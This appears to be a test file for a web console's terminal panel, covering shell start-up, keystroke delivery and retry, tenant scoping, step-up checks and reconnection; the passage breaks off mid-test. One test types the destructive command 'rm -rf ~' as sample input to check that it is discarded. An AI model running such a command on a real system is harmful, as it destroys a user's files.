// SPDX-FileCopyrightText: 2026 Olivares AI
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPL-3.0-only section 7(a) disclaim warranty and limit liability: see DISCLAIMER.md at the repository root.
//
// The terminals of a folder: they start nothing until a person asks, hand the window size
// to the server, carry what is typed and what is printed, end cleanly, and outlive the view
// that shows them. xterm.js draws into a real browser's layout, which jsdom does not have, so
// a recording double stands in for it; the panel, the terminal store and the stream parser
// are the production ones.
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import {
  render as renderUi,
  screen,
  waitFor,
  within,
} from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { act, type ReactElement } from 'react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { useTenantStore } from '@/stores/tenant'
import { useStepUpStore } from '@/stores/step-up'

const xterm = vi.hoisted(() => {
  interface Fake {
    rows: number
    cols: number
    written: string[]
    textarea: HTMLTextAreaElement
    disposed: boolean
    data: ((d: string) => void)[]
    resized: ((s: { rows: number; cols: number }) => void)[]
    options: Record<string, unknown>
    selected: (() => void)[]
    selection: string
    keys: ((e: KeyboardEvent) => boolean)[]
    lines: string[]
    allSelected: boolean
    scrolled: string
    focused: number
    linkProviders: {
      provideLinks: (
        y: number,
        cb: (
          links: { text: string; activate: () => void }[] | undefined,
        ) => void,
      ) => void
    }[]
  }
  // The clipboard providers the screens were given: what a program's OSC 52 reaches.
  const clipboard: { writeText: (s: string, t: string) => Promise<void> }[] = []
  // What the link addon of each screen does with an address a person clicks.
  const webLinks: ((event: MouseEvent, uri: string) => void)[] = []
  return { terms: [] as Fake[], clipboard, webLinks }
})

vi.mock('@xterm/xterm', () => {
  class Terminal {
    rows = 30
    cols = 100
    written: string[] = []
    textarea = document.createElement('textarea')
    disposed = false
    data: ((d: string) => void)[] = []
    resized: ((s: { rows: number; cols: number }) => void)[] = []
    options: Record<string, unknown> = {}
    unicode = { activeVersion: '6' }
    selected: (() => void)[] = []
    selection = ''
    keys: ((e: KeyboardEvent) => boolean)[] = []
    lines: string[] = []
    linkProviders: {
      provideLinks: (
        y: number,
        cb: (l: { text: string; activate: () => void }[] | undefined) => void,
      ) => void
    }[] = []
    opened = false
    allSelected = false
    scrolled = ''
    focused = 0
    selectAll() {
      this.allSelected = true
    }
    scrollToTop() {
      this.scrolled = 'top'
    }
    scrollToBottom() {
      this.scrolled = 'bottom'
    }
    constructor(options: Record<string, unknown>) {
      this.options = options
      xterm.terms.push(this)
    }
    loadAddon() {}
    open(el: HTMLElement) {
      this.opened = true
      el.appendChild(this.textarea)
    }
    registerLinkProvider(p: (typeof this.linkProviders)[number]) {
      this.linkProviders.push(p)
      return { dispose() {} }
    }
    get buffer() {
      return {
        active: {
          viewportY: 0,
          getLine: (y: number) =>
            this.lines[y] === undefined
              ? undefined
              : { translateToString: () => this.lines[y] },
        },
      }
    }
    focus() {
      this.focused++
    }
    // A screen parses later, and answers a device query (ESC [ c) as typed input.
    write(bytes: Uint8Array, done?: () => void) {
      const text = new TextDecoder().decode(bytes)
      this.written.push(text)
      queueMicrotask(() => {
        if (text.includes('\x1b[c')) this.data.forEach((cb) => cb('\x1b[?1;2c'))
        done?.()
      })
    }
    // A paste reaches the shell as typed input, as a real screen sends it. A screen that
    // was never opened has no textarea to paste through and throws.
    paste(text: string) {
      if (!this.opened) throw new TypeError('no textarea')
      this.data.forEach((cb) => cb(text))
    }
    attachCustomKeyEventHandler(cb: (e: KeyboardEvent) => boolean) {
      this.keys.push(cb)
    }
    hasSelection() {
      return this.selection !== ''
    }
    getSelection() {
      return this.selection
    }
    onData(cb: (d: string) => void) {
      this.data.push(cb)
      return { dispose() {} }
    }
    onResize(cb: (s: { rows: number; cols: number }) => void) {
      this.resized.push(cb)
      return { dispose() {} }
    }
    onSelectionChange(cb: () => void) {
      this.selected.push(cb)
      return { dispose() {} }
    }
    dispose() {
      this.disposed = true
    }
  }
  return { Terminal }
})
vi.mock('@xterm/addon-fit', () => ({
  FitAddon: class {
    fit() {}
  },
}))
vi.mock('@xterm/addon-search', () => ({
  SearchAddon: class {
    findNext() {
      return true
    }
    findPrevious() {
      return true
    }
    clearDecorations() {}
  },
}))
vi.mock('@xterm/addon-web-links', () => ({
  WebLinksAddon: class {
    constructor(handler: (event: MouseEvent, uri: string) => void) {
      xterm.webLinks.push(handler)
    }
  },
}))
vi.mock('@xterm/addon-unicode11', () => ({ Unicode11Addon: class {} }))
vi.mock('@xterm/addon-clipboard', () => ({
  ClipboardAddon: class {
    constructor(
      _base: unknown,
      provider: { writeText: (s: string, t: string) => Promise<void> },
    ) {
      xterm.clipboard.push(provider)
    }
  },
}))
vi.mock('@xterm/addon-webgl', () => ({
  WebglAddon: class {
    onContextLoss() {}
    dispose() {}
  },
}))
vi.mock('@xterm/xterm/css/xterm.css', () => ({}))
// The person the terminals belong to: their list is kept for them in this browser.
vi.mock('@/lib/auth/context', () => ({
  useAuth: () => ({ principal: { kind: 'user', user_id: 'u1' } }),
}))
vi.mock('@/lib/api/sessions/api', async (orig) => ({
  ...(await orig<typeof import('@/lib/api/sessions/api')>()),
  agentOpsApi: {
    listFiles: vi.fn(),
    readFile: vi.fn(),
    startTerminal: vi.fn(),
    listTerminals: vi.fn(),
    terminalInput: vi.fn(),
    terminalSize: vi.fn(),
    closeTerminal: vi.fn(),
  },
}))

import { agentOpsApi, agentOpsKeys } from '@/lib/api/sessions/api'
import i18n from '@/lib/i18n'
import { ApiError, NetworkError } from '@/lib/api/errors'
import { useClientSettings } from '@/features/settings/preferences'
import { TooltipProvider } from '@/components/ui/tooltip'
import { chordKeys } from '@/lib/keybindings/model'
import { MarkdownText } from './markdown-text'
import { RunInTerminalContext } from './run-in-terminal'
import {
  SessionTerminal,
  TerminalPanel,
  useTerminalGroup,
} from './session-terminal'
import { unsafeCommand } from './run-in-terminal'
import { clipboardWriteAllowed, resetTerminalGroups } from './terminal-store'
import { linksIn } from './terminal-links'
import { terminalFont } from './terminal-theme'
import { withEveryLanguage } from '@/test/languages'

withEveryLanguage()

// The panel reads the folder's scripts through the query cache, like Details.
function render(ui: ReactElement) {
  const client = new QueryClient({
    defaultOptions: { queries: { retry: false } },
  })
  return renderUi(ui, {
    wrapper: ({ children }) => (
      <QueryClientProvider client={client}>
        <TooltipProvider delayDuration={0}>{children}</TooltipProvider>
      </QueryClientProvider>
    ),
  })
}

// The names at the top of the folder, as the engine lists them.
const projectFiles = (...names: string[]) =>
  vi.mocked(agentOpsApi.listFiles).mockResolvedValue({
    path: '',
    entries: names.map((name) => ({
      name,
      path: name,
      type: 'file',
      size: 1,
      mode: '-rw-r--r--',
      mtime: '2026-11-10T00:00:00Z',
    })),
    has_more: false,
  })

let push: (text: string) => void = () => {}
let end: () => void = () => {}
let streams = 0
// The streams still open: a browser on HTTP/1.1 has six connections to the engine in all.
let openStreams = 0
const streamUrls: string[] = []
let started = 0
// The open streams by terminal id: several terminals are read at once.
const feeds = new Map<string, { push: (t: string) => void; end: () => void }>()
let nextStatus: number[] = []
// The error code a refused stream's envelope names; none: an empty body.
let refusalCode: string | undefined

beforeEach(() => {
  vi.clearAllMocks()
  window.localStorage.clear()
  xterm.terms.length = 0
  xterm.clipboard.length = 0
  xterm.webLinks.length = 0
  streams = 0
  openStreams = 0
  streamUrls.length = 0
  started = 0
  feeds.clear()
  resetTerminalGroups()
  nextStatus = []
  refusalCode = undefined
  vi.spyOn(globalThis, 'fetch').mockImplementation((async (
    input: RequestInfo | URL,
    init?: RequestInit,
  ) => {
    // Only the terminal's stream stays open; anything else (a language dictionary) answers.
    if (!String(input).includes('/terminals/'))
      return new Response('{}', {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      })
    const status = nextStatus.shift() ?? 200
    if (status !== 200)
      return new Response(
        refusalCode
          ? JSON.stringify({ error: { code: refusalCode, message: 'refused' } })
          : '{}',
        { status, headers: { 'Content-Type': 'application/json' } },
      )
    streams++
    openStreams++
    streamUrls.push(String(input))
    init?.signal?.addEventListener('abort', () => openStreams--)
    const enc = new TextEncoder()
    let controller!: ReadableStreamDefaultController<Uint8Array>
    const body = new ReadableStream<Uint8Array>({
      start(c) {
        controller = c
      },
    })
    push = (text) => controller.enqueue(enc.encode(text))
    end = () => controller.close()
    const id = /\/terminals\/([^/]+)\/stream/.exec(String(input))?.[1] ?? ''
    feeds.set(id, { push, end })
    return new Response(body, {
      status: 200,
      headers: { 'Content-Type': 'text/event-stream' },
    })
  }) as typeof fetch)
  projectFiles()
  vi.mocked(agentOpsApi.readFile).mockRejectedValue(
    new ApiError(404, 'not_found', 'absent'),
  )
  vi.mocked(agentOpsApi.startTerminal).mockImplementation(async () => ({
    terminal: `term_${++started}`,
    confinement: 'landlock',
    confinement_reason: '',
    idle_seconds: 0,
    reconnect_seconds: 0,
    shell: '',
  }))
  vi.mocked(agentOpsApi.listTerminals).mockResolvedValue({ items: [] })
  vi.mocked(agentOpsApi.terminalInput).mockResolvedValue({})
  vi.mocked(agentOpsApi.terminalSize).mockResolvedValue({})
  vi.mocked(agentOpsApi.closeTerminal).mockResolvedValue({ closed: true })
})

afterEach(() => {
  vi.restoreAllMocks()
  useStepUpStore.getState().clear()
})

// Terminals this browser remembers, which the server still holds for this person.
const rememberTerminals = (ids: string[]) => {
  window.localStorage.setItem(
    `olivares.terminals.v2.${JSON.stringify([JSON.stringify(['user', 'u1']), '', 'ws_1'])}`,
    JSON.stringify({
      items: ids.map((id, i) => ({ id, title: `Terminal ${i + 1}` })),
      active: 0,
    }),
  )
  vi.mocked(agentOpsApi.listTerminals).mockResolvedValue({
    items: ids.map((terminal) => ({ terminal, shell: 'bash' })),
  } as Awaited<ReturnType<typeof agentOpsApi.listTerminals>>)
}

const frame = (o: number, text: string) =>
  `event: out\ndata: {"o":${o},"d":"${btoa(text)}"}\n\n`

async function openIt() {
  const user = userEvent.setup()
  render(<SessionTerminal workspaceRef="ws_1" />)
  await user.click(screen.getByRole('button', { name: 'Open terminal' }))
  await waitFor(() => expect(streams).toBe(1))
  return user
}

describe('SessionTerminal', () => {
  it('starts nothing until a person asks', () => {
    render(<SessionTerminal workspaceRef="ws_1" />)
    const open = screen.getByRole('button', { name: 'Open terminal' })
    // The empty tab is its one action; what the shell is, is that action's hover.
    expect(screen.getByTestId('session-terminal').textContent).toBe(
      'Open terminal',
    )
    expect(open).toHaveAttribute(
      'title',
      expect.stringContaining('each command line you type is recorded'),
    )
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    expect(streams).toBe(0)
    expect(xterm.terms).toHaveLength(0)
  })

  it('opens a shell at the size the screen has and prints what the shell prints', async () => {
    await openIt()
    expect(agentOpsApi.startTerminal).toHaveBeenCalledWith(
      'ws_1',
      {
        rows: 30,
        cols: 100,
      },
      { tenant: null },
    )
    act(() => push(frame(0, 'olivares:~$ ')))
    await waitFor(() =>
      expect(xterm.terms[0].written).toEqual(['olivares:~$ ']),
    )
    expect(screen.getByRole('group', { name: 'Terminal' })).toBeInTheDocument()
  })

  it('names the input for a screen reader', async () => {
    await openIt()
    expect(xterm.terms[0].textarea.getAttribute('aria-label')).toBe(
      'Terminal input',
    )
  })

  it('carries what is typed to the shell and the window size when it changes', async () => {
    await openIt()
    act(() => xterm.terms[0].data.forEach((cb) => cb('git status\r')))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        'git status\r',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
    act(() =>
      xterm.terms[0].resized.forEach((cb) => cb({ rows: 12, cols: 40 })),
    )
    await waitFor(() =>
      expect(agentOpsApi.terminalSize).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        {
          rows: 12,
          cols: 40,
        },
        { tenant: null },
      ),
    )
  })

  // A KEYSTROKE IS NEVER LOST. A request the server could not take (the transport failed, or
  // the engine was briefly unavailable) is sent again, before what was typed after it, and
  // the person hears of it only when it still cannot be sent.
  it('sends a keystroke the transport failed to deliver again, in order', async () => {
    await openIt()
    vi.mocked(agentOpsApi.terminalInput).mockRejectedValueOnce(
      new NetworkError('The server is unreachable.'),
    )
    act(() => xterm.terms[0].data.forEach((cb) => cb('a')))
    act(() => xterm.terms[0].data.forEach((cb) => cb('b')))
    await waitFor(
      () => {
        const sent = vi
          .mocked(agentOpsApi.terminalInput)
          .mock.calls.map((call) => call[2])
          .join('')
        expect(sent.endsWith('ab')).toBe(true)
      },
      { timeout: 5000 },
    )
    const sent = vi
      .mocked(agentOpsApi.terminalInput)
      .mock.calls.map((call) => call[2])
    expect(sent[0]).toBe('a')
    expect(sent.slice(1).join('')).toBe('ab')
  })

  // A KEYSTROKE IS TYPED EXACTLY ONCE. Each input carries this tab's stream and its number,
  // and an input sent again after its answer was lost carries the same ones, so the engine
  // types it once however often it arrives; the next input carries the next number.
  it('sends an input again with its stream and number, and the next with the next number', async () => {
    await openIt()
    vi.mocked(agentOpsApi.terminalInput).mockRejectedValueOnce(
      new NetworkError('The server is unreachable.'),
    )
    act(() => xterm.terms[0].data.forEach((cb) => cb('x')))
    await waitFor(
      () =>
        expect(
          vi.mocked(agentOpsApi.terminalInput).mock.calls.length,
        ).toBeGreaterThanOrEqual(2),
      { timeout: 5000 },
    )
    act(() => xterm.terms[0].data.forEach((cb) => cb('y')))
    await waitFor(() =>
      expect(
        vi.mocked(agentOpsApi.terminalInput).mock.calls.length,
      ).toBeGreaterThanOrEqual(3),
    )
    const calls = vi.mocked(agentOpsApi.terminalInput).mock.calls
    const position = (i: number) =>
      calls[i][4] as { stream: string; seq: number } | undefined
    expect(calls.map((c) => c[2])).toEqual(['x', 'x', 'y'])
    expect(position(0)?.stream).toMatch(/^[A-Za-z0-9_-]{1,64}$/)
    expect(position(1)).toEqual(position(0))
    expect(position(2)).toEqual({
      stream: position(0)?.stream,
      seq: (position(0)?.seq ?? 0) + 1,
    })
  })

  it('gives a touch keyboard the keys it lacks', async () => {
    const user = await openIt()
    await user.click(screen.getByRole('button', { name: 'Ctrl+C' }))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        '\x03',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
  })

  // A SHELL'S WRITES GO TO THE TENANT IT WAS OPENED IN. They are not mutations react-query
  // can pause, but a keystroke can be queued behind one still on its way: it names the
  // tenant of the shell's group, fixed when the shell opened, never a fresh read.
  it('sends a keystroke queued across a tenant switch to the tenant the shell opened in', async () => {
    useTenantStore.setState({ activeTenant: 't1' })
    try {
      await openIt()
      expect(agentOpsApi.startTerminal).toHaveBeenCalledWith(
        'ws_1',
        { rows: 30, cols: 100 },
        { tenant: 't1' },
      )
      let release = () => {}
      vi.mocked(agentOpsApi.terminalInput).mockImplementationOnce(
        () =>
          new Promise((resolve) => {
            release = () => resolve({})
          }),
      )
      act(() => xterm.terms[0].data.forEach((cb) => cb('a')))
      act(() => xterm.terms[0].data.forEach((cb) => cb('b')))
      act(() => useTenantStore.setState({ activeTenant: 't2' }))
      await act(async () => release())

      await waitFor(() =>
        expect(agentOpsApi.terminalInput).toHaveBeenCalledTimes(2),
      )
      for (const call of vi.mocked(agentOpsApi.terminalInput).mock.calls)
        expect(call[3]).toEqual({ tenant: 't1' })
    } finally {
      act(() => useTenantStore.setState({ activeTenant: null }))
    }
  })

  it('ends a shell in the tenant it was opened in', async () => {
    useTenantStore.setState({ activeTenant: 't1' })
    try {
      const user = await openIt()
      await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
      await user.click(screen.getByRole('button', { name: 'Close terminal' }))
      expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_1', {
        tenant: 't1',
      })
    } finally {
      act(() => useTenantStore.setState({ activeTenant: null }))
    }
  })

  it('asks before it closes a running shell, then ends it and returns to the idle panel', async () => {
    const user = await openIt()
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    // Nothing is ended until the person confirms.
    expect(agentOpsApi.closeTerminal).not.toHaveBeenCalled()
    await user.click(screen.getByRole('button', { name: 'Close terminal' }))
    expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_1', {
      tenant: null,
    })
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
    expect(xterm.terms[0].disposed).toBe(true)
  })

  it('says the shell ended and offers a new one', async () => {
    const user = await openIt()
    act(() => push('event: exit\ndata: {"code":0}\n\n'))
    expect(
      await screen.findByText('The terminal ended (exit 0).'),
    ).toBeInTheDocument()
    // An ended terminal closes without asking.
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    expect(agentOpsApi.closeTerminal).not.toHaveBeenCalled()
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
  })

  // A terminal behind the server's extra check asks for it where the person is: the
  // step-up opens naming the act, and once it is done the terminal opens by itself.
  it('asks for the extra check naming the terminal, and opens it once that is done', async () => {
    vi.mocked(agentOpsApi.startTerminal).mockRejectedValueOnce(
      new ApiError(403, 'step_up_required', 'confirm'),
    )
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Opening a terminal needs the extra check this server asks for. Complete it in the dialog; the terminal then opens.',
    )
    expect(streams).toBe(0)
    const request = useStepUpStore.getState().request
    expect(request?.action).toBe('terminal')
    expect(request?.retry).toBeTypeOf('function')
    // The person completes the step-up: the act resumes, with no second click.
    act(() => request?.retry?.())
    await waitFor(() => expect(streams).toBe(1))
    expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(2)
    expect(screen.queryByRole('alert')).toBeNull()
  })

  // An open terminal whose step-up lapsed. The server ends its stream and refuses
  // the reconnect, and every keystroke, until the check is met again; the shell runs on.
  const streamReads = () =>
    vi
      .mocked(globalThis.fetch)
      .mock.calls.filter(([input]) => String(input).includes('/stream')).length
  it('asks for the extra check when an open terminal is refused for it, and reconnects once it is done', async () => {
    nextStatus = [403]
    refusalCode = 'step_up_required'
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Opening a terminal needs the extra check this server asks for. Complete it in the dialog; the terminal then opens.',
    )
    const request = useStepUpStore.getState().request
    expect(request?.action).toBe('terminal')
    expect(request?.retry).toBeTypeOf('function')
    // Retrying cannot meet the check: the stream is not asked again until it is met.
    expect(streamReads()).toBe(1)
    expect(streams).toBe(0)
    act(() => request?.retry?.())
    await waitFor(() => expect(streams).toBe(1))
    expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(1)
    expect(screen.queryByRole('alert')).toBeNull()
  })
  // What is typed while the check is due ran unseen (a terminal does not echo locally): it
  // is discarded, never replayed under the fresh check, and the terminal says so.
  it('sends nothing typed while the extra check is due, and says so once it is done', async () => {
    await openIt()
    vi.mocked(agentOpsApi.terminalInput).mockRejectedValueOnce(
      new ApiError(403, 'step_up_required', 'confirm'),
    )
    act(() => xterm.terms[0].data.forEach((cb) => cb('rm -rf ~\r')))
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Opening a terminal needs the extra check this server asks for.',
    )
    const request = useStepUpStore.getState().request
    expect(request?.retry).toBeTypeOf('function')
    // More typing asks nothing of the server and is not kept.
    act(() => xterm.terms[0].data.forEach((cb) => cb('pwd\r')))
    expect(agentOpsApi.terminalInput).toHaveBeenCalledTimes(1)
    act(() => request?.retry?.())
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'What you typed while the extra check was due was not sent. Type it again if you still want it to run.',
    )
    expect(agentOpsApi.terminalInput).toHaveBeenCalledTimes(1)
    // What is typed after the check reaches the shell, and only that.
    act(() => xterm.terms[0].data.forEach((cb) => cb('ls\r')))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenLastCalledWith(
        'ws_1',
        'term_1',
        'ls\r',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
    expect(agentOpsApi.terminalInput).toHaveBeenCalledTimes(2)
    // The engine types a stream's inputs only in order, and the refused one never comes: what
    // follows the check goes in a new stream, numbered from one, so the shell does not wait.
    const calls = vi.mocked(agentOpsApi.terminalInput).mock.calls
    const position = (i: number) =>
      calls[i][4] as { stream: string; seq: number } | undefined
    expect(position(1)?.seq).toBe(1)
    expect(position(1)?.stream).toMatch(/^[A-Za-z0-9_-]{1,64}$/)
    expect(position(1)?.stream).not.toBe(position(0)?.stream)
  })
  it('keeps the way to try again when the extra check is closed undone', async () => {
    vi.mocked(agentOpsApi.startTerminal).mockRejectedValueOnce(
      new ApiError(403, 'step_up_required', 'confirm'),
    )
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await screen.findByRole('alert')
    act(() => useStepUpStore.getState().clear())
    expect(streams).toBe(0)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
  })

  // The person's right to a terminal in this folder was withdrawn: the server refuses the
  // stream (403) on every request. Asking again cannot change that, so the console does not
  // keep asking every few seconds: the terminal ends, and the person is told why, once.
  it('stops asking for a terminal whose right was withdrawn, and says why once', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      rememberTerminals(['term_9'])
      nextStatus = Array<number>(100).fill(403)
      refusalCode = 'forbidden'
      render(<SessionTerminal workspaceRef="ws_1" />)
      await act(() => vi.advanceTimersByTimeAsync(30_000))
      expect(streamReads()).toBe(1)
      expect(screen.getByRole('alert')).toHaveTextContent(
        'You no longer have the right to use a terminal in this folder, so this terminal has ended.',
      )
      expect(screen.queryByText(/Reconnecting/)).toBeNull()
      // The remembered terminal is forgotten: the panel offers a new one.
      expect(
        screen.getByRole('button', { name: 'Open terminal' }),
      ).toBeInTheDocument()
      expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })
  it('ends an open terminal when its stream is refused for a right withdrawn, and asks no more', async () => {
    await openIt()
    nextStatus = Array<number>(100).fill(403)
    refusalCode = 'forbidden'
    act(() => end())
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'You no longer have the right to use a terminal in this folder, so this terminal has ended.',
    )
    const asked = streamReads()
    await new Promise((r) => setTimeout(r, 1_200))
    expect(streamReads()).toBe(asked)
    expect(screen.queryByText(/Reconnecting/)).toBeNull()
  })

  it('returns to the idle panel, quietly, when the shell it remembers is gone', async () => {
    rememberTerminals(['term_gone'])
    nextStatus = [404]
    render(<SessionTerminal workspaceRef="ws_1" />)
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
    expect(screen.queryByText(/ended/i)).toBeNull()
    expect(screen.queryByRole('alert')).toBeNull()
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
  })

  it('asks a refused shell once, and forgets it', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      rememberTerminals(['term_refused'])
      nextStatus = Array<number>(100).fill(403)
      render(<SessionTerminal workspaceRef="ws_1" />)
      await act(() => vi.advanceTimersByTimeAsync(60_000))
      expect(nextStatus).toHaveLength(99)
      expect(streams).toBe(0)
      expect(
        screen.getByRole('button', { name: 'Open terminal' }),
      ).toBeInTheDocument()
      expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })

  it('follows a change of language without restarting the terminal or opening another', async () => {
    await openIt()
    expect(xterm.terms[0].textarea.getAttribute('aria-label')).toBe(
      'Terminal input',
    )
    await act(() => i18n.changeLanguage('es'))
    try {
      await waitFor(() =>
        expect(xterm.terms[0].textarea.getAttribute('aria-label')).toBe(
          i18n.getFixedT('es', 'sessions')('terminal.input'),
        ),
      )
      expect(xterm.terms).toHaveLength(1)
      expect(xterm.terms[0].disposed).toBe(false)
      expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(1)
    } finally {
      await act(() => i18n.changeLanguage('en'))
    }
  })

  it('names a new terminal in the reader language, and keeps a name a person gave it', async () => {
    const user = userEvent.setup()
    rememberTerminals(['term_7'])
    await act(() => i18n.changeLanguage('ja'))
    try {
      render(<SessionTerminal workspaceRef="ws_1" />)
      const ja = i18n.getFixedT('ja', 'sessions')
      // A tab remembered by an earlier console under its English default is numbered anew.
      expect(
        await screen.findByRole('tab', {
          name: ja('terminal.numbered', { number: 1 }),
        }),
      ).toBeInTheDocument()
      await user.click(screen.getByRole('button', { name: ja('terminal.new') }))
      const second = await screen.findByRole('tab', {
        name: ja('terminal.numbered', { number: 2 }),
      })
      expect(ja('terminal.numbered', { number: 2 })).not.toBe('Terminal 2')
      await user.dblClick(second)
      const name = screen.getByRole('textbox', { name: ja('terminal.rename') })
      await user.clear(name)
      await user.type(name, 'Terminal 9{Enter}')
      await act(() => i18n.changeLanguage('en'))
      // What a person typed is kept as typed, in every language.
      expect(
        await screen.findByRole('tab', { name: 'Terminal 9' }),
      ).toBeInTheDocument()
      expect(
        screen.getByRole('tab', { name: 'Terminal 1' }),
      ).toBeInTheDocument()
    } finally {
      await act(() => i18n.changeLanguage('en'))
    }
  })

  it('takes back the shell this browser had before a reload without a click', async () => {
    rememberTerminals(['term_7'])
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(streams).toBe(1))
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    act(() => push(frame(0, 'still here')))
    await waitFor(() => expect(xterm.terms[0].written).toEqual(['still here']))
    act(() => end())
  })

  // The server keeps a shell until it is closed, so the view keeps asking for it: three
  // minutes without a connection (the limit was one) end nothing, and the stream resumes.
  it('keeps asking for a shell the server still holds, however long the connection stays down', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      rememberTerminals(['term_9'])
      nextStatus = Array<number>(100).fill(503)
      render(<SessionTerminal workspaceRef="ws_1" />)
      await act(() => vi.advanceTimersByTimeAsync(180_000))
      expect(screen.queryByText(/ended/i)).toBeNull()
      expect(screen.getByRole('status')).toHaveTextContent('Reconnecting')
      nextStatus = []
      await act(() => vi.advanceTimersByTimeAsync(6_000))
      expect(streams).toBe(1)
      expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })
})

describe('the terminals outlive the view', () => {
  it('finds the same screen and scrollback when the view comes back, with what it missed', async () => {
    const user = userEvent.setup()
    const first = render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    act(() => push(frame(0, 'build ok\r\n')))
    await waitFor(() =>
      expect(xterm.terms[0].written).toEqual(['build ok\r\n']),
    )

    // Another session is shown; this one's view is gone, and so is its connection: the
    // shell keeps running on the server, which keeps its output.
    first.unmount()
    expect(xterm.terms[0].disposed).toBe(false)
    expect(openStreams).toBe(0)

    // Back again, the screen is given what it missed, from where it was.
    render(<SessionTerminal workspaceRef="ws_1" />)
    await screen.findByRole('tab', { name: 'Terminal 1' })
    await waitFor(() => expect(streams).toBe(2))
    expect(streamUrls[1]).toContain('from=10')
    act(() => push(frame(10, 'while away\r\n')))
    await waitFor(() =>
      expect(xterm.terms[0].written).toEqual([
        'build ok\r\n',
        'while away\r\n',
      ]),
    )
    // Nothing was started again: one shell, one screen, one open stream.
    expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(1)
    expect(xterm.terms).toHaveLength(1)
    expect(openStreams).toBe(1)
    expect(agentOpsApi.closeTerminal).not.toHaveBeenCalled()
  })

  it('keeps three terminals at once, each with its own stream, and closes one alone', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    await user.click(screen.getByRole('button', { name: 'New terminal' }))
    await waitFor(() => expect(streams).toBe(2))
    await user.click(screen.getByRole('button', { name: 'New terminal' }))
    await waitFor(() => expect(streams).toBe(3))
    expect(screen.getAllByRole('tab')).toHaveLength(3)
    expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(3)

    // Each stream prints on its own screen; a terminal is read while it is shown.
    await user.click(screen.getByRole('tab', { name: 'Terminal 2' }))
    await waitFor(() => expect(streams).toBe(4))
    act(() => feeds.get('term_2')!.push(frame(0, 'second')))
    await waitFor(() => expect(xterm.terms[1].written).toEqual(['second']))
    expect(xterm.terms[0].written).toEqual([])

    await user.click(screen.getByRole('button', { name: 'Close Terminal 2' }))
    await user.click(screen.getByRole('button', { name: 'Close terminal' }))
    expect(agentOpsApi.closeTerminal).toHaveBeenCalledTimes(1)
    expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_2', {
      tenant: null,
    })
    expect(screen.getAllByRole('tab')).toHaveLength(2)
    expect(xterm.terms[0].disposed).toBe(false)
    expect(xterm.terms[2].disposed).toBe(false)
  })

  it('splits to show a second terminal beside the first, and renames a terminal', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    expect(screen.getAllByTestId('terminal-screen')).toHaveLength(1)
    await user.click(screen.getByRole('button', { name: 'Split' }))
    await waitFor(() => expect(streams).toBe(2))
    await waitFor(() =>
      expect(screen.getAllByTestId('terminal-screen')).toHaveLength(2),
    )
    await user.click(screen.getByRole('button', { name: 'Close split' }))
    await waitFor(() =>
